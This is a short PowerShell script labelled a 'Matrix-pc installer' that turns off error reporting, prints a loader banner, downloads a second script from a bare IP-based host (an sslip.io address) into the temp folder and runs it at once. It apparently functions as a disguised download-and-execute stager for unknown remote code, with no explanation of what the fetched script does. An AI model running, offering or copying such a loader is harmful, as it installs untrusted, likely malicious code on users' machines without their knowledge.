# Matrix-pc installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Matrix-pc loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Matrix-pc.ps1' -OutFile $p
& $p
